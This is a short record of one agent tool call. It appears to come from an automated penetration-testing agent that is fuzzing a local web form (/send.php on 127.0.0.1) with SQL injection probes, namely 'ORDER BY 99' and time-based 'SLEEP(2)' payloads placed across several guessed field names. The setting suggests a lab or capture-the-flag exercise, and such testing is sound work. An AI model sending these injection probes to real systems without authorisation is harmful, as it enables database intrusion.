# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"其他字段名 × ORDER BY 99 / SLEEP 探针，检验隐藏字段是否进入 SQL","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":5,"exclude-size":"18568","fuzztag":true,"max-body-size":0,"max-requests":40,"packet":"POST /send.php HTTP/1.1\r\nHost: 127.0.0.1:33084\r\nContent-Type: application/x-www-form-urlencoded\r\nConnection: close\r\n\r\n{{params(f)}}={{params(p)}}\u0026email=e@t.com\u0026phone=1\u0026subject=s\r\n","redirect-times":0,"timeout":15,"variables":{"f":["fullname","fname","name","message","comment","action","send","submit"],"p":["1 ORDER BY 99-- -","1' AND SLEEP(2)-- -"]}},"identifier":"alt_field_names_probe"}
```

